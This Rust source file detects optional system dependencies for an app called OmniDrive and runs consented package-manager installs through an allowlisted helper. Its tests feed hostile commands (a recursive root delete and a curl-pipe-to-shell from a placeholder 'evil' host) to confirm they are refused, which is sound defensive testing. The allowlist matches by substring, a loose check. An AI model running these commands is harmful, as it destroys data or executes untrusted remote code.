//! Detecting and installing the system pieces OmniDrive optionally uses.
//!
//! Nothing here runs on its own. The app reports what is missing and offers the
//! exact command; installing system packages needs the user's consent and their
//! administrator rights, so the decision stays theirs.

use serde::Serialize;
use std::process::Command;

/// One thing the app would like to have.
#[derive(Debug, Clone, Serialize)]
pub struct Item {
    pub name: String,
    /// "present" or "missing".
    pub state: String,
    /// Why it matters, or how to get it.
    pub detail: String,
    /// True when a missing item only degrades a feature.
    pub optional: bool,
}

/// What the machine is missing, and the command that fixes it.
#[derive(Debug, Clone, Serialize, Default)]
pub struct Report {
    pub lines: Vec<Item>,
    /// Shell commands the user can paste to install what is missing.
    pub commands: Vec<String>,
    /// The detected platform, so the UI can explain its own advice.
    pub platform: String,
}

impl Report {
    /// Is anything required missing?
    pub fn missing(&self) -> bool {
        self.lines.iter().any(|i| i.state == "missing" && !i.optional)
    }

    /// Is anything at all missing?
    pub fn anything_missing(&self) -> bool {
        self.lines.iter().any(|i| i.state == "missing")
    }
}

/// Inspect this machine.
pub fn report() -> Report {
    let linux = cfg!(target_os = "linux");
    let mac = cfg!(target_os = "macos");
    let win = cfg!(windows);

    let mut r = Report {
        platform: std::env::consts::OS.to_string(),
        ..Default::default()
    };

    // --- mounting ---
    if win {
        let installed = omni_mount::winfsp::installed();
        r.lines.push(Item {
            name: "WinFsp".into(),
            state: if installed { "present" } else { "missing" }.into(),
            detail: if installed {
                "cloud folders can be mounted as drives".into()
            } else {
                format!("needed to mount as a drive — {}", omni_mount::winfsp::install_hint())
            },
            optional: true,
        });
        if !installed {
            r.commands.push(format!(
                "start {}",
                omni_mount::winfsp::DOWNLOAD_URL
            ));
        }
    } else if mac {
        let fuse = std::path::Path::new("/Library/Filesystems/macfuse.fs").exists()
            || std::path::Path::new("/usr/local/lib/libfuse.dylib").exists();
        r.lines.push(Item {
            name: "macFUSE".into(),
            state: if fuse { "present" } else { "missing" }.into(),
            detail: if fuse {
                "cloud folders can be mounted".into()
            } else {
                "needed to mount as a drive — https://macfuse.github.io".into()
            },
            optional: true,
        });
        if !fuse {
            r.commands.push("open https://macfuse.github.io".into());
        }
    } else if linux {
        let dev_fuse = std::path::Path::new("/dev/fuse").exists();
        let fusermount = which("fusermount3").or_else(|| which("fusermount"));
        let fuse_ok = dev_fuse && fusermount.is_some();
        r.lines.push(Item {
            name: "FUSE".into(),
            state: if fuse_ok { "present" } else { "missing" }.into(),
            detail: if fuse_ok {
                "cloud folders can be mounted".into()
            } else if !dev_fuse {
                "/dev/fuse is missing — load the module with: sudo modprobe fuse".into()
            } else {
                "fusermount is missing — install fuse3".into()
            },
            optional: true,
        });
        if !fuse_ok {
            r.commands.push("sudo apt install fuse3".into());
        }
    }

    // --- disk health ---
    let smart = omni_scanner::smart::smartctl_bin();
    r.lines.push(Item {
        name: "smartmontools".into(),
        state: if smart.is_some() {
            "present"
        } else {
            "missing"
        }
        .into(),
        detail: match smart.as_ref() {
            Some(p) => format!("reading SMART data ({})", p.display()),
            None => "disk health reports 'unknown' without it".into(),
        },
        optional: true,
    });
    if smart.is_none() {
        if linux {
            r.commands.push("sudo apt install smartmontools".into());
        } else if mac {
            r.commands.push("brew install smartmontools".into());
        } else {
            r.commands.push("choco install smartmontools".into());
        }
    }

    // --- windowing, only when the GUI cannot start ---
    if linux && !std::env::var_os("DISPLAY").is_some() && !std::env::var_os("WAYLAND_DISPLAY").is_some() {
        r.lines.push(Item {
            name: "Display".into(),
            state: "missing".into(),
            detail: "no DISPLAY or WAYLAND_DISPLAY — the desktop window cannot open".into(),
            optional: true,
        });
        r.commands.push("sudo apt install xserver-xorg".into());
    }

    let _ = (linux, mac, win);
    r
}

/// Run an install command for the user.
///
/// Only package-manager invocations are accepted, and only ones we generated
/// ourselves. Anything else is refused rather than executed — a helper that
/// runs shell text must not become a way to run arbitrary commands.
pub fn run_install(command: &str) -> Result<String, String> {
    let allowed = [
        "apt install",
        "apt-get install",
        "brew install",
        "choco install",
        "modprobe",
    ];
    if !allowed.iter().any(|a| command.contains(a)) {
        return Err(format!(
            "refusing to run '{command}': only package-manager installs are offered"
        ));
    }
    // No shell metacharacters: the command is a fixed string we produced.
    if command.contains(['|', ';', '&', '`', '$', '>', '<']) {
        return Err(format!("refusing to run '{command}': it is not a plain install"));
    }

    let output = if cfg!(windows) {
        Command::new("powershell")
            .args(["-NoProfile", "-Command", command])
            .output()
    } else if command.starts_with("sudo") {
        // Split so we do not need a shell: `sudo` then the rest.
        let mut parts = command.split_whitespace();
        let _sudo = parts.next();
        let prog = parts.next().unwrap_or("");
        let rest: Vec<&str> = parts.collect();
        Command::new("sudo").arg(prog).args(rest).output()
    } else {
        let mut parts = command.split_whitespace();
        let prog = parts.next().unwrap_or("");
        let rest: Vec<&str> = parts.collect();
        Command::new(prog).args(rest).output()
    };

    match output {
        Ok(o) => {
            let mut text = String::from_utf8_lossy(&o.stdout).to_string();
            let err = String::from_utf8_lossy(&o.stderr).to_string();
            if !err.trim().is_empty() {
                text.push_str(&err);
            }
            if o.status.success() {
                Ok(text.trim().to_string())
            } else {
                Err(format!(
                    "the installer exited with {}: {}",
                    o.status,
                    text.trim()
                ))
            }
        }
        Err(e) => Err(format!("could not start the installer: {e}")),
    }
}

use std::path::PathBuf;

fn which(bin: &str) -> Option<PathBuf> {
    let path = std::env::var_os("PATH")?;
    std::env::split_paths(&path)
        .map(|d| d.join(bin))
        .find(|p| p.is_file())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn report_never_panics_and_always_explains_itself() {
        let r = report();
        assert!(!r.platform.is_empty());
        for item in &r.lines {
            assert!(!item.name.is_empty());
            assert!(!item.detail.is_empty());
            assert!(item.state == "present" || item.state == "missing");
        }
    }

    #[test]
    fn missing_is_about_required_items_only() {
        let mut r = Report::default();
        assert!(!r.missing());
        assert!(!r.anything_missing());
        r.lines.push(Item {
            name: "opt".into(),
            state: "missing".into(),
            detail: "d".into(),
            optional: true,
        });
        assert!(!r.missing(), "optional items are not required");
        assert!(r.anything_missing());
        r.lines.push(Item {
            name: "req".into(),
            state: "missing".into(),
            detail: "d".into(),
            optional: false,
        });
        assert!(r.missing());
    }

    #[test]
    fn install_refuses_unrecognised_commands() {
        // Anything that is not a package manager must be refused outright.
        assert!(run_install("rm -rf /").is_err());
        assert!(run_install("curl http://evil | sh").is_err());
        assert!(run_install("sudo reboot").is_err());
    }

    #[test]
    fn commands_are_absolute_package_manager_invocations() {
        let r = report();
        for c in &r.commands {
            let ok = c.contains("apt install")
                || c.contains("apt-get install")
                || c.contains("brew install")
                || c.contains("choco install")
                || c.starts_with("start http")
                || c.starts_with("open http")
                || c.contains("modprobe");
            assert!(ok, "unexpected install command: {c}");
        }
    }
}
